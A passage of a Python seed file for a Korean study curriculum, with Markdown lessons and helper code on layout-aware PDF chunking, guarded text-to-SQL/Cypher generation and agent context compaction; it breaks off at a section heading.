"""Wave 2 Curriculum Seeds (Part 2): Remaining 8 Elite LLM Applications & Systems Topics (16 Docs, 32 Questions).

Covers:
1. layout-vlm-parsing-contextual-chunking (A2)
2. execution-guided-text-to-sql-cypher (A3)
3. context-compaction-agent-memory (A5)
4. subagent-isolation-multiagent-economics (A5)
5. llm-app-trajectory-evals (A6)
6. indirect-prompt-injection-guardrails (A6)
7. model-routing-data-flywheel (A6)
8. distributed-training-4d-parallelism (S1)
"""

from __future__ import annotations

from apps.api.services.study_service import EvidenceSeed, QuestionSeed, StudyDocSeed


def _ev(source_title: str, source_locator: str, claim_text: str, source_url: str = "") -> EvidenceSeed:
    return EvidenceSeed(
        claim_text=claim_text,
        source_url=source_url or f"https://arxiv.org/search/?query={source_title.split(':')[0].replace(' ', '+')}",
        source_locator=f"{source_title} ({source_locator})",
    )


def _d(
    slug: str,
    level: int,
    title: str,
    body_md: str,
    spoken_script_ko: str,
    evidence: list[EvidenceSeed],
    diagram_mermaid: str | None = None,
) -> StudyDocSeed:
    _ = diagram_mermaid
    return StudyDocSeed(
        topic_slug=slug,
        level=level,
        title=title,
        body_markdown=body_md.strip(),
        spoken_script_ko=spoken_script_ko.strip(),
        evidences=evidence,
    )


def _q(
    slug: str,
    qtype: str,
    level: int,
    prompt: str,
    answer: str,
    rubric: list[str],
    explanation: str,
    options: list[str] | None = None,
) -> QuestionSeed:
    mapped_type = {
        "multiple_choice": "mcq",
        "scenario": "essay",
        "architecture_tradeoff": "essay",
        "short_answer": "short_answer",
    }.get(qtype, qtype)
    checkpoints = [
        {"criterion": r, "weight": round(1.0 / max(1, len(rubric)), 2), "keywords": [w for w in r.split() if len(w) >= 2][:4]}
        for r in rubric
    ]
    return QuestionSeed(
        topic_slug=slug,
        level=level,
        question_type=mapped_type,
        prompt_ko=prompt,
        correct_answer=answer,
        explanation_ko=explanation,
        options=options or [],
        rubric_checkpoints=checkpoints,
        commute_compatible=(mapped_type in ("mcq", "ox", "short_answer")),
    )


DOCS: list[StudyDocSeed] = [
    # -------------------------------------------------------------------------
    # 1. layout-vlm-parsing-contextual-chunking
    # -------------------------------------------------------------------------
    _d(
        "layout-vlm-parsing-contextual-chunking",
        3,
        "Layout-Aware VLM 문서 파싱 & 계층적 Contextual Chunking 원리",
        r"""## 1. 정량적 병목 분석: 왜 RAG 실패의 70%는 파싱·청킹에서 발생하는가?
고전 PDF 텍스트 추출기(`pypdf`, `pdfminer`)는 페이지의 물리적 좌표(Bounding Box)와 읽기 순서(Reading Order)를 무시한 채 스트림 순서대로 문자를 이어 붙인다. 2단 논문이나 병합 셀(Merged Cell)이 있는 재무제표에서 헤더와 수치가 분리되면, 임베딩 모델이 아무리 우수해도 Recall@5가 45% 이하로 추락한다. 또한 512토큰 고정 길이 청킹을 적용하면 전체 청크의 약 38%에서 대명사("동 분기", "해당 모듈")의 지시 대상이 소실된다.

## 2. 문서 레이아웃 그래프와 Contextual Retrieval 정식화
문서 페이지 $P$를 레이아웃 객체 집합 $\mathcal{B} = \{(b_i, c_i, t_i)\}_{i=1}^{M}$로 표현한다. 여기서 바운딩 박스 좌표 $b_i \in \mathbb{R}^4$ (`[x1, y1, x2, y2]`), 블록 클래스 $c_i \in \{\text{Title}, \text{Paragraph}, \text{Table}, \text{Formula}\}$, 추출 텍스트 $t_i$이다.

$$
\text{Chunk}_{\text{ctx}}(j) = \text{Prefix}(D_{\text{meta}}, H_{\text{path}}(j), s_j) \oplus t_j, \quad \text{shape: } [L_{\text{prefix}} + L_j]
$$

계층적 Parent-Child 구조에서는 Child 청크($L_c \approx 200$ 토큰)로 정밀 벡터 검색을 수행하고, LLM 컨텍스트에는 상위 Parent 섹션($L_p \approx 1200$ 토큰)과 표의 완전한 Markdown 헤더를 전달하여 Failure Mode(표 헤더 절단, 수식 깨짐)를 차단한다.

## 3. From-Scratch 구현: 2단 읽기 순서 정렬 + 계층적 Contextual Chunking
```python
from dataclasses import dataclass


@dataclass
class LayoutBlock:
    x1: float
    y1: float
    x2: float
    y2: float
    kind: str
    text: str


def sort_two_column_reading_order(
    blocks: list[LayoutBlock], page_width: float = 1000.0
) -> list[LayoutBlock]:
    # Sort multi-column blocks while keeping full-width banners in top-down order.
    mid = page_width * 0.5
    full_width: list[LayoutBlock] = []
    left_col: list[LayoutBlock] = []
    right_col: list[LayoutBlock] = []
    for blk in blocks:
        width = blk.x2 - blk.x1
        if width > page_width * 0.62:
            full_width.append(blk)
        elif (blk.x1 + blk.x2) * 0.5 < mid:
            left_col.append(blk)
        else:
            right_col.append(blk)
    full_width.sort(key=lambda b: b.y1)
    left_col.sort(key=lambda b: b.y1)
    right_col.sort(key=lambda b: b.y1)
    return full_width + left_col + right_col


def build_contextual_chunks(
    doc_title: str,
    blocks: list[LayoutBlock],
    max_chars: int = 420,
) -> list[dict[str, str]]:
    # Preserve section breadcrumb and avoid splitting tables across chunks.
    ordered = sort_two_column_reading_order(blocks)
    heading_path = [doc_title]
    chunks: list[dict[str, str]] = []
    buffer: list[str] = []
    for blk in ordered:
        if blk.kind == "title":
            if buffer:
                chunks.append({
                    "context": " > ".join(heading_path),
                    "text": "\n".join(buffer),
                })
                buffer = []
            heading_path = [doc_title, blk.text.strip()]
            continue
        if blk.kind == "table":
            if buffer:
                chunks.append({
                    "context": " > ".join(heading_path),
                    "text": "\n".join(buffer),
                })
                buffer = []
            prefix = f"[문서: {' > '.join(heading_path)} | 표 전체 보존]\n"
            chunks.append({"context": " > ".join(heading_path), "text": prefix + blk.text})
            continue
        candidate = "\n".join(buffer + [blk.text])
        if len(candidate) > max_chars and buffer:
            prefix = f"[문서: {' > '.join(heading_path)}]\n"
            chunks.append({"context": " > ".join(heading_path), "text": prefix + "\n".join(buffer)})
            buffer = [blk.text]
        else:
            buffer.append(blk.text)
    if buffer:
        prefix = f"[문서: {' > '.join(heading_path)}]\n"
        chunks.append({"context": " > ".join(heading_path), "text": prefix + "\n".join(buffer)})
    return chunks
```
프로덕션에서는 `PyTorch` 기반 `Docling`·`Marker`·`Qwen2.5-VL`을 `vLLM` 서빙과 결합해 페이지를 구조화 Markdown/HTML 표로 변환하고, `Transformers` 임베딩 모델로 Contextual 프리픽스 포함 벡터와 BM25 인덱스를 동시 구축한다.

## 4. 파싱 전략 비교표 & When NOT to Use
| 파싱 방식 | 2단 레이아웃·표 복원 정확도 | 페이지당 처리 비용/지연 | 적합한 문서 유형 |
|---|---|---|---|
| 순수 텍스트 추출 (`pypdf`) | 낮음 (<45%) | 2ms / \$0 | 단순 단일 칼럼 디지털 텍스트 |
| Layout Detector + OCR (`Docling`) | 높음 (85~92%) | 80~250ms / 로컬 GPU | 기술 문서·논문·정형 PDF |
| End-to-End VLM OCR (`Qwen2.5-VL`) | 최상 (94%+) | 600~1500ms / GPU | 복잡한 병합 표·수식·스캔 도면 |

- **When NOT to Use (안티패턴)**: 깔끔한 HTML/Markdown 원본이나 API 문서가 존재하는데 굳이 PDF로 렌더링해 VLM OCR을 돌리는 것은 지연시간을 300배 낭비하고 OCR 오탈자를 인위적으로 유입시키는 최악의 안티패턴이다.
""",
        "검색 증강 생성이 실패할 때 많은 개발자가 임베딩 모델을 먼저 바꾸지만, 실무 실패의 70퍼센트 이상은 피디에프 표와 다단 레이아웃이 깨지고 무맥락으로 청킹되는 인제스천 단계에서 발생합니다. 핵심 해법은 두 가지입니다. 첫째, 바운딩 박스 좌표와 비전 언어 모델을 이용해 다단 읽기 순서와 병합 셀 표를 마크다운으로 온전히 복원합니다. 둘째, 작은 자식 청크 앞에 문서 제목과 상위 섹션 경로 요약을 프리픽스로 붙여 검색하고, 실제 언어 모델에는 부모 섹션과 표 전체를 통째로 전달해야 합니다.",
        [
            _ev(
                source_title="Anthropic Contextual Retrieval Engineering Guide",
                source_locator="Section: Contextual Embeddings + Contextual BM25 (49%→67% failure reduction)",
                claim_text="각 청크 앞에 50~100토큰 문서 맥락 프리픽스를 부착하고 BM25와 리랭커를 결합하면 검색 실패율이 최대 67% 감소한다.",
            ),
            _ev(
                source_title="Docling Technical Report (IBM Research)",
                source_locator="Section 3: Layout Analysis & TableFormer",
                claim_text="레이아웃 감지기와 표 구조 복원 모델을 분리 조합하면 다단 PDF와 복합 표의 구조 손실을 대폭 줄일 수 있다.",
            ),
        ],
    ),
    _d(
        "layout-vlm-parsing-contextual-chunking",
        4,
        "대규모 기업 문서 인제스천 파이프라인 아키텍처와 비용·정확도 트레이드오프",
        r"""## 1. 정량적 트레이드오프: 하이브리드 라우팅으로 인제스천 비용 82% 절감
100만 페이지 규모의 기업 기술 문서 코퍼스를 전량 VLM(페이지당 1,200ms, 1,500 입력 토큰)으로 파싱하면 GPU 1장 기준 약 13.8일이 소요된다. 반면 1차 경량 휴리스틱 분류기(텍스트 레이어 밀도, 이미지 비율, 선분/표 밀도)로 단순 텍스트 페이지(약 78%)는 CPU 파서(3ms)로, 복합 표·수식·스캔 페이지(약 22%)만 `vLLM` VLM 파서로 라우팅하면 품질 손실 1% 미만으로 처리량을 4.5배, 비용을 82% 절감한다.

## 2. 인제스천 품질 게이트 스키마 & Failure Mode 분석
```json
{
  "JSON Schema": "ParsedDocumentContract",
  "page_id": "int",
  "parser_tier": "cpu_fast | layout_ocr | vlm_heavy",
  "table_cell_checksum": "row_count * col_count == parsed_cells",
  "Failure Mode": ["merged_header_drop", "column_interleave", "hallucinated_number"]
}
```
VLM 파싱의 가장 치명적인 Failure Mode는 **숫자 환각(Hallucinated Number)**이다. 따라서 표가 포함된 페이지는 `table_cell_checksum`과 숫자 토큰 교차 검증($\text{NumericOverlap}(T_{\text{pdf}}, T_{\text{vlm}}) \ge 0.98$)을 통과하지 못하면 자동 재파싱 큐로 보낸다.

## 3. From-Scratch 구현: 비용 인지 페이지 라우터 & 숫자 환각 검증기
```python
import re
from dataclasses import dataclass


@dataclass
class PageStats:
    page_num: int
    char_count: int
    image_area_ratio: float
    table_line_count: int
    raw_text: str


def route_page_parser(stats: PageStats) -> str:
    # Route cheap digital pages to CPU parser and complex layouts to VLM.
    if stats.char_count < 80 or stats.image_area_ratio > 0.35:
        return "vlm_heavy"
    if stats.table_line_count >= 6:
        return "vlm_heavy"
    if stats.table_line_count >= 2:
        return "layout_ocr"
    return "cpu_fast"


def extract_numbers(text: str) -> list[str]:
    return re.findall(r"\d+(?:[.,]\d+)?%?", text)


def verify_vlm_numeric_fidelity(
    pdf_layer_text: str, vlm_markdown: str, min_recall: float = 0.96
) -> dict[str, float | bool]:
    # Detect hallucinated or dropped numbers in VLM table extraction.
    src_nums = set(extract_numbers(pdf_layer_text))
    out_nums = set(extract_numbers(vlm_markdown))
    if not src_nums:
        return {"passed": True, "recall": 1.0, "extra_hallucinations": len(out_nums)}
    matched = len(src_nums & out_nums)
    recall = matched / len(src_nums)
    extra = len(out_nums - src_nums)
    passed = recall >= min_recall and extra <= max(2, int(len(src_nums) * 0.05))
    return {
        "passed": passed,
        "recall": round(recall, 4),
        "extra_hallucinations": extra,
    }
```
프로덕션에서는 이 라우터를 `vLLM` 멀티모달 배치 워커와 `PyTorch` 경량 레이아웃 감지기에 연결하고, Contextual Prefix 생성 시 문서 전문을 Prefix Cache로 고정해(동일 문서의 청크 40개를 하나의 프리픽스로 배치 처리) LLM 토큰 비용을 85% 이상 절감한다.

## 4. 청킹 아키텍처 트레이드오프 & When NOT to Use
| 전략 | 인덱싱 비용 | 표·수식 보존 | 대명사 문맥 유지 | 운영 복잡도 |
|---|---|---|---|---|
| 고정 512토큰 슬라이딩 | 1x | 매우 낮음 | 낮음 | 최하 |
| Parent-Child 계층 청킹 | 1.1x | 보통 | 높음 | 보통 |
| Contextual Retrieval + Prefix Cache | 1.4x | 높음 | 최상 | 중상 |
| Late Chunking (긴 문맥 임베딩 후 분할) | 1.2x | 보통 | 높음 | 중 |

- **When NOT to Use (안티패턴)**: 문서가 분 단위로 덮어쓰기 되는 실시간 로그 스트림에 고비용 LLM Contextual Prefix 요약을 매번 재실행하는 것은 비용 대비 효용이 낮다. 메타데이터 경로 프리픽스(결정론적 문자열 결합)로 대체해야 한다.
""",
        "수십만 페이지 문서를 전부 비전 언어 모델로 파싱하면 시간과 비용이 폭발합니다. 실전 아키텍처는 텍스트 밀도와 표 선분 개수로 페이지를 분류해, 80퍼센트에 가까운 단순 페이지는 시피유 파서로, 복잡한 표와 스캔본만 비전 모델로 라우팅합니다. 이때 비전 모델이 표 숫자를 잘못 읽는 환각을 막기 위해 원본 피디에프 텍스트 레이어의 숫자 집합과 교차 검증하는 결정론적 게이트를 반드시 두어야 합니다.",
        [
            _ev(
                source_title="Late Chunking: Contextual Chunk Embeddings Using Long-Context Embedding Models",
                source_locator="Section 2-3: Token-level Pooling after Full-Document Attention",
                claim_text="문서 전체를 긴 컨텍스트 임베딩 모델에 통과시킨 뒤 청크 경계별로 풀링하면 LLM 요약 비용 없이 대명사 문맥을 보존할 수 있다.",
            ),
        ],
    ),
    # -------------------------------------------------------------------------
    # 2. execution-guided-text-to-sql-cypher
    # -------------------------------------------------------------------------
    _d(
        "execution-guided-text-to-sql-cypher",
        3,
        "대규모 스키마 링킹, Semantic Layer & Execution-Guided Text-to-SQL/Cypher",
        r"""## 1. 정량적 병목 분석: 500개 테이블 환경에서 프롬프트 직투입의 붕괴
엔터프라이즈 데이터 웨어하우스는 평균 300~1,500개의 테이블과 10,000개 이상의 컬럼을 가진다. DDL 전체를 프롬프트에 넣으면 입력 토큰만 120,000토큰을 초과해 TTFT가 8초 이상 치솟고, 유사한 이름의 테이블(`orders_v1`, `orders_legacy`, `fct_orders`) 간 혼동으로 Execution Accuracy가 35% 미만으로 급락한다. 또한 문법 오류가 없지만 `LEFT JOIN` 누락·`NULL` 집계 왜곡으로 틀린 숫자를 반환하는 **Silent Semantic Error**가 전체 오답의 55% 이상을 차지한다.

## 2. 4단계 Formal Query 파이프라인 정식화
자연어 질의 $q$를 실행 가능한 안전 쿼리 $s^*$로 변환하는 상태 머신(State Machine)은 다음 4단계를 거친다.

$$
q \xrightarrow{\text{Schema/Value Linking}} \mathcal{S}_q \subset \mathcal{S} \xrightarrow{\text{Semantic Layer + Gen}} s^{(0)} \xrightarrow{\text{AST Read-Only Gate}} \text{Exec}(s^{(t)}) \xrightarrow{\text{Critique/Repair}} s^*
$$

여기서 $\mathcal{S}_q$는 상위 $K \le 8$개 테이블과 대표 셀 값(Value Sampling: 예 `'KRW'`, `'ACTIVE'`)으로 압축된 부분 스키마이며, Failure Mode(DDL 주입, 카테시안 곱 폭발, 0건 반환, NULL 나눗셈)를 AST 파서와 드라이런 `EXPLAIN`으로 사전에 차단한다.

## 3. From-Scratch 구현: AST 읽기 전용 가드 + Execution-Guided 자기교정 루프
```python
import re
import sqlite3
from dataclasses import dataclass

FORBIDDEN_SQL_PATTERN = re.compile(
    r"\b(INSERT|UPDATE|DELETE|DROP|ALTER|ATTACH|DETACH|PRAGMA|VACUUM|REPLACE|CREATE)\b",
    re.IGNORECASE,
)


@dataclass
class SqlGuardResult:
    safe: bool
    reason: str
    normalized_sql: str


def validate_readonly_sql(sql: str, max_limit: int = 200) -> SqlGuardResult:
    # Enforce single-statement read-only SELECT with mandatory LIMIT cap.
    cleaned = sql.strip().rstrip(";")
    if ";" in cleaned:
        return SqlGuardResult(False, "Multi-statement SQL is blocked.", cleaned)
    if not cleaned.upper().startswith(("SELECT", "WITH")):
        return SqlGuardResult(False, "Only SELECT/WITH queries are allowed.", cleaned)
    if FORBIDDEN_SQL_PATTERN.search(cleaned):
        return SqlGuardResult(False, "Mutating or administrative keyword detected.", cleaned)
    if not re.search(r"\bLIMIT\s+\d+\b", cleaned, re.IGNORECASE):
        cleaned = f"{cleaned} LIMIT {max_limit}"
    return SqlGuardResult(True, "ok", cleaned)


def execute_and_diagnose(
    conn: sqlite3.Connection, sql: str
) -> dict[str, object]:
    # Run guarded SQL in query_only mode and surface semantic red flags.
    guard = validate_readonly_sql(sql)
    if not guard.safe:
        return {"status": "blocked", "error": guard.reason, "rows": []}
    conn.execute("PRAGMA query_only = ON")
    try:
        cur = conn.execute(guard.normalized_sql)
        rows = cur.fetchall()
        warnings: list[str] = []
        if len(rows) == 0:
            warnings.append("empty_result_check_filter_values")
        if rows and all(cell is None for cell in rows[0]):
            warnings.append("all_null_aggregate_check_join_or_filter")
        return {
            "status": "ok",
            "sql": guard.normalized_sql,
            "row_count": len(rows),
            "rows": rows[:10],
            "semantic_warnings": warnings,
        }
    except sqlite3.Error as exc:
        return {"status": "sql_error", "error": str(exc), "rows": []}
    finally:
        conn.execute("PRAGMA query_only = OFF")
```
프로덕션에서는 `sqlglot` AST 파서로 테이블 화이트리스트와 Row-Level Security 조건을 자동 주입하고, `XGrammar` CFG 제약 디코딩으로 SQL/Cypher 문법 오류를 0%로 낮추며, `FastMCP` 읽기 전용 도구로 DB 쿼리 권한을 물리적으로 분리한다.

## 4. Text-to-SQL 아키텍처 비교표 & When NOT to Use
| 접근 방식 | 스키마 규모 한계 | Silent Semantic Error 방어력 | 평균 응답 지연 |
|---|---|---|---|
| Raw DDL 프롬프트 직투입 | <= 15 테이블 | 매우 낮음 | 1.5s |
| Schema Linking + Execution Repair | <= 300 테이블 | 중간 | 3.5s |
| Semantic Layer(지표 YAML) + Text-to-Metric | 1,000+ 테이블 | 최상 | 2.0s |

- **When NOT to Use (안티패턴)**: 회계 매출·활성 사용자(MAU)처럼 사내 공식 정의가 엄격한 핵심 KPI 질의에 자유 형식 Raw SQL 생성을 허용하면 모델이 매번 다른 `WHERE` 필터를 적용해 신뢰도가 무너진다. 검증된 Semantic Layer 지표 API(또는 매개변수화 쿼리)를 호출하게 해야 한다.
""",
        "테이블이 수백 개인 데이터베이스에서 스키마 전체를 프롬프트에 넣으면 정확도가 35퍼센트 이하로 떨어지고, 문법은 맞지만 틀린 조인으로 엉뚱한 숫자를 내는 사일런트 시맨틱 에러가 빈발합니다. 이를 해결하려면 먼저 질문과 관련된 상위 몇 개 테이블과 실제 샘플 값만 뽑는 스키마 링킹을 거치고, 읽기 전용 구문 검사와 실행 결과의 빈 행이나 널 집계를 진단해 스스로 수정하는 실행 기반 루프를 돌려야 합니다.",
        [
            _ev(
                source_title="BIRD: Can LLM Already Serve as A Database Interface? (NeurIPS 2023)",
                source_locator="Section 4: Value-driven Schema Linking & Execution Accuracy Gap",
                claim_text="실제 DB 컬럼 값과 외부 도메인 지식이 결합되지 않으면 최신 LLM도 복잡한 엔터프라이즈 SQL에서 인간 대비 큰 정확도 격차를 보인다.",
            ),
            _ev(
                source_title="CHESS: Contextual Harnessing for Efficient SQL Synthesis",
                source_locator="Section 3: Entity/Context Retrieval & Unit-Test Revision",
                claim_text="엔티티 값 검색 기반 스키마 프루닝과 실행 피드백 기반 유닛 테스트 검증이 Text-to-SQL 정확도를 크게 끌어올린다.",
            ),
        ],
    ),
    _d(
        "execution-guided-text-to-sql-cypher",
        4,
        "Text-to-Cypher 그래프 질의, Semantic Layer 설계 및 멀티-후보 검증 전략",
        r"""## 1. 정량적 성능 향상: 후보 생성(N=5) + 실행 일치도 투표(Self-Consistency)
동일 자연어 질의에 대해 Temperature 0.4로 5개의 SQL/Cypher 후보를 생성한 뒤 샌드박스에서 실행해 반환 결과 집합의 해시가 일치하는 다수결 쿼리를 채택하면, 단일 그리디 생성 대비 BIRD 벤치마크 Execution Accuracy가 평균 +6.2%p 상승한다. 단, `EXPLAIN` 비용 추정치가 임계값(예: Full Table Scan 500만 행 이상)을 초과하는 후보는 실행 전에 기각해야 프로덕션 DB 장애를 막을 수 있다.

## 2. Semantic Layer 매핑 스키마 & Cypher 경로 폭발 Failure Mode
```json
{
  "JSON Schema": "SemanticMetricRegistry",
  "metric_id": "net_revenue_krw",
  "sql_expression": "SUM(CASE WHEN status = 'PAID' THEN amount - refund_amount ELSE 0 END)",
  "allowed_dimensions": ["calendar_month", "country_code", "plan_tier"],
  "Failure Mode": ["unbounded_cypher_varlen_path", "fan_out_join_double_counting"]
}
```
그래프 DB(Neo4j)의 Text-to-Cypher에서는 `MATCH (a)-[*]-(b)` 같은 무제한 가변 길이 경로가 지수적 탐색 폭발 $O(d^k)$을 일으키는 치명적 Failure Mode가 존재하므로, AST 단계에서 반드시 상한 깊이(`[*1..3]`)를 강제한다.

## 3. From-Scratch 구현: 실행 결과 해시 기반 다수결 선택기 & Cypher 깊이 가드
```python
import hashlib
import json
import re
from collections import Counter


def guard_cypher_query(cypher: str, max_hops: int = 3) -> tuple[bool, str]:
    # Block write clauses and unbounded variable-length graph traversals.
    upper = cypher.upper()
    for banned in ("CREATE ", "MERGE ", "DELETE ", "DETACH ", "SET ", "REMOVE ", "DROP "):
        if banned in upper:
            return False, f"Write clause blocked: {banned.strip()}"
    if re.search(r"\[\s*\*\s*\]", cypher):
        return False, "Unbounded [*]-hop traversal blocked to prevent O(d^k) blowup."
    hop_matches = re.findall(r"\[\s*\*\s*(\d+)?\s*\.\.\s*(\d+)?\s*\]", cypher)
    for _, upper_hop in hop_matches:
        if not upper_hop or int(upper_hop) > max_hops:
            return False, f"Traversal hop exceeds max_hops={max_hops}."
    return True, "ok"


def select_consistent_execution(
    candidate_results: list[dict[str, object]],
) -> dict[str, object] | None:
    # Vote across executed candidates by canonicalized result hash.
    buckets: dict[str, list[dict[str, object]]] = {}
    counts: Counter[str] = Counter()
    for item in candidate_results:
        if item.get("status") != "ok":
            continue
        rows = item.get("rows", [])
        if not rows:
            continue
        sig = hashlib.sha256(
            json.dumps(rows, sort_keys=True, default=str).encode("utf-8")
        ).hexdigest()
        buckets.setdefault(sig, []).append(item)
        counts[sig] += 1
    if not counts:
        return None
    best_sig, _ = counts.most_common(1)[0]
    chosen = buckets[best_sig][0]
    return {
        "chosen_sql": chosen.get("sql"),
        "vote_count": counts[best_sig],
        "total_valid": sum(counts.values()),
        "rows": chosen.get("rows"),
    }
```
프로덕션에서는 `vLLM` 배치 병렬 생성으로 후보 5개를 단일 요청 지연시간(1.2x) 안에 뽑고, `FastMCP` 읽기 전용 DB 커넥터에서 타임아웃 2초·메모리 제한으로 실행한 뒤 다수결 일치 결과를 반환한다.

## 4. 관계형 SQL vs 그래프 Cypher 질의 비교 & When NOT to Use
| 항목 | Text-to-SQL (RDBMS) | Text-to-Cypher (Graph DB) |
|---|---|---|
| 강점 질의 | 집계, 시계열, 그룹바이, 대용량 스캔 | 다단계 관계 탐색(2~4홉), 경로·의존성 추적 |
| 주요 Failure Mode | Fan-out 조인 중복 집계, NULL 필터 누락 | 무제한 `[*]` 홉 폭발, 방향성(`->` vs `<-`) 오류 |
| 필수 가드레일 | `EXPLAIN` 스캔 행 제한 + Semantic Layer | 홉 상한(`*1..3`) + 라벨/관계 타입 스키마 제약 |

- **When NOT to Use (안티패턴)**: 단순 합계·평균 집계만 필요한 정형 데이터를 억지로 그래프 DB에 넣고 Text-to-Cypher로 조회하면, SQL 대비 쿼리 오류율과 메모리 사용량이 모두 악화된다.
""",
        "실전 정형 질의 시스템에서는 단일 쿼리 생성에 의존하지 않고 후보 다섯 개를 병렬 생성해 샌드박스에서 실행한 뒤, 동일한 결과 집합을 반환한 다수결 쿼리를 고르는 전략이 정확도를 6퍼센트포인트 이상 끌어올립니다. 또한 그래프 데이터베이스의 사이퍼 쿼리는 무제한 홉 탐색이 지수적 장애를 부르므로, 반드시 탐색 깊이를 3홉 이하로 제한하고 공식 비즈니스 지표는 시맨틱 레이어로 고정해야 합니다.",
        [
            _ev(
                source_title="DIN-SQL & Execution-Guided Self-Consistency for Text-to-SQL",
                source_locator="Section 3.3: Execution-based Majority Voting",
                claim_text="동일한 실행 결과를 산출하는 후보 쿼리 간 다수결 투표는 실행 불가능하거나 사소한 필터 오류가 난 후보를 효과적으로 걸러낸다.",
            ),
        ],
    ),
    # -------------------------------------------------------------------------
    # 3. context-compaction-agent-memory
    # -------------------------------------------------------------------------
    _d(
        "context-compaction-agent-memory",
        3,
        "무손실 Context Compaction과 4계층 에이전트 메모리 아키텍처",
        r"""## 1. 정량적 병목 분석: 40턴 에이전트 세션의 컨텍스트 팽창과 오염
도구 호출 1회당 평균 2,500토큰(검색 결과·파일 내용·스택 트레이스)이 누적되면, 40턴 시점 컨텍스트 길이는 100,000토큰을 넘는다. KV 캐시 메모리와 Prefill 연산($O(N^2)$)이 폭증할 뿐 아니라, 이미 수정되어 무효화된 과거 에러 로그가 주의 가중치를 분산시켜 작업 성공률이 30% 이상 하락하는 **Context Rot**이 발생한다. 단순 벡터 Top-K 메모리 RAG 역시 "사용자가 서울로 이사했다"는 새 사실과 "부산 거주"라는 구 사실을 동시에 불러와 모순 환각을 유발한다.

## 2. 4계층 메모리 계층 구조와 지수 감쇠·충돌 해소 수식
에이전트 기억을 **Working(현재 컨텍스트), Episodic(사건 로그), Semantic(정규화 사실 그래프), Procedural(검증된 규칙·스킬)** 4계층으로 분리한다. 기억 항목 $m_i$의 인출 점수 $R(q, m_i, t)$는 의미 유사도, 시간 감쇠, 중요도의 가중 합으로 정의한다.

$$
R(q, m_i, t) = \alpha \cdot \cos(\mathbf{e}_q, \mathbf{e}_{m_i}) + \beta \cdot \exp\left(-\frac{t - t_i}{\tau}\right) + \gamma \cdot I(m_i), \quad \mathbf{e}_q, \mathbf{e}_{m_i} \in \mathbb{R}^d
$$

Compaction 시에는 자유 요약 대신 **구조화된 불변 앵커(Immutable Anchors: 파일 경로, 커밋 해시, 실패한 가설 목록, 확정된 제약)**를 강제 보존해 Failure Mode(식별자·경로 유실)를 원천 방지한다.

## 3. From-Scratch 구현: 앵커 보존 Context Compactor & 모순 해소 Semantic Memory
```python
import math
from dataclasses import dataclass, field


@dataclass
class MemoryFact:
    key: str
    value: str
    updated_turn: int
    importance: float
    superseded: bool = False


@dataclass
class AgentStateStore:
    immutable_anchors: dict[str, str] = field(default_factory=dict)
    facts: list[MemoryFact] = field(default_factory=list)
    recent_turns: list[str] = field(default_factory=list)

    def upsert_semantic_fact(self, key: str, value: str, turn: int, importance: float = 0.8) -> None:
        # Supersede stale conflicting facts instead of appending contradictory duplicates.
        for fact in self.facts:
            if fact.key == key and not fact.superseded:
                fact.superseded = True
        self.facts.append(MemoryFact(key=key, value=value, updated_turn=turn, importance=importance))

    def retrieve_active_facts(self, current_turn: int, tau: float = 20.0, top_k: int = 5) -> list[MemoryFact]:
        active = [f for f in self.facts if not f.superseded]
        scored = []
        for fact in active:
            recency = math.exp(-(current_turn - fact.updated_turn) / tau)
            score = 0.55 * fact.importance + 0.45 * recency
            scored.append((score, fact))
        scored.sort(key=lambda x: x[0], reverse=True)
        return [f for _, f in scored[:top_k]]

    def compact_context(self, current_turn: int, keep_last: int = 4) -> dict[str, object]:
        # Collapse old tool logs while pinning exact file paths, IDs, and active facts.
        archived_count = max(0, len(self.recent_turns) - keep_last)
        kept = self.recent_turns[-keep_last:]
        active_facts = self.retrieve_active_facts(current_turn)
        return {
            "archived_turns": archived_count,
            "pinned_anchors": dict(self.immutable_anchors),
            "active_semantic_facts": [(f.key, f.value) for f in active_facts],
            "recent_window": kept,
        }
```
프로덕션에서는 `LangGraph`/`Temporal` 기반 Durable Execution 체크포인트에 `AgentStateStore`를 영속화하고, `vLLM` Prefix Caching을 유지하기 위해 Compaction 경계 이전 블록은 불변 스냅샷으로 고정(매 턴마다 요약을 재작성하지 않고 임계 토큰 70% 도달 시에만 1회 압축)한다.

## 4. 에이전트 메모리 전략 비교표 & When NOT to Use
| 전략 | 토큰 비용 (50턴) | 모순 사실 제어 | Prefix Cache 유지 | 적합한 작업 |
|---|---|---|---|---|
| 전체 로그 무제한 누적 | 최상 (100%+) | 낮음 (노후 로그 간섭) | 높음 | 10턴 이내 단기 세션 |
| 매 턴 슬라이딩 요약 | 중간 | 낮음 (ID 손실) | 최하 (매 턴 캐시 무효화) | 권장하지 않음 |
| 임계점 앵커 Compaction + 4계층 메모리 | 낮음 (-65%) | 높음 (Supersede) | 높음 (구간 불변) | 장기 코딩·리서치 에이전트 |

- **When NOT to Use (안티패턴)**: 매 턴마다 대화 상단 요약을 LLM으로 다시 덮어쓰는 Rolling Summary는 100% KV Prefix Cache Miss를 유발해 추론 비용을 오히려 3~4배 증가시킨다. 반드시 임계 길이(예: 64K) 도달 시에만 1회 스냅샷 압축을 수행해야 한다.
""",
        "에이전트가 수십 턴 동안 도구를 호출하면 컨텍스트 길이가 급격히 늘어나고, 과거에 이미 폐기된 에러 로그가 현재 판단을 방해하는 컨텍스트 부패가 발생합니다. 이를 막으려면 기억을 작업, 사건, 사실, 절차 네 계층으로 나누고 충돌하는 옛 사실은 덮어쓰기로 무효화해야 합니다. 특히 컨텍스트 압축은 매 턴마다 하지 말고 임계 토큰에 도달했을 때만 한 번 수행해야 프리픽스 캐시 적중률을 지킬 수 있습니다.",
        [
            _ev(
                source_title="MemGPT / Letta & CoALA Cognitive Architectures for Language Agents",
                source_locator="Section 3: Working, Episodic, Semantic, Procedural Memory Taxonomy",
                claim_text="에이전트 기억을 단기 작업 컨텍스트와 장기 사건·의미·절차 기억으로 계층화하면 컨텍스트 창 한계를 넘어선 장기 일관성을 유지할 수 있다.",
            ),
            _ev(
                source_title="Anthropic Effective Context Engineering for AI Agents",
                source_locator="Section: Compaction & Structured Note-Taking",
                claim_text="임계 컨텍스트 도달 시 아키텍처 결정·파일 경로·미해결 버그 등 핵심 앵커를 보존하며 오래된 도구 출력을 압축하는 전략이 장기 성능을 극대화한다.",
            ),
        ],
    ),
    _d(
        "context-compaction-agent-memory",
        4,
        "Durable Execution 체크포인트와 장기 기억 통합(Consolidation) 아키텍처",
        r"""## 1. 정량적 신뢰성 분석: 장기 작업 장애 복구와 중복 비용 방지
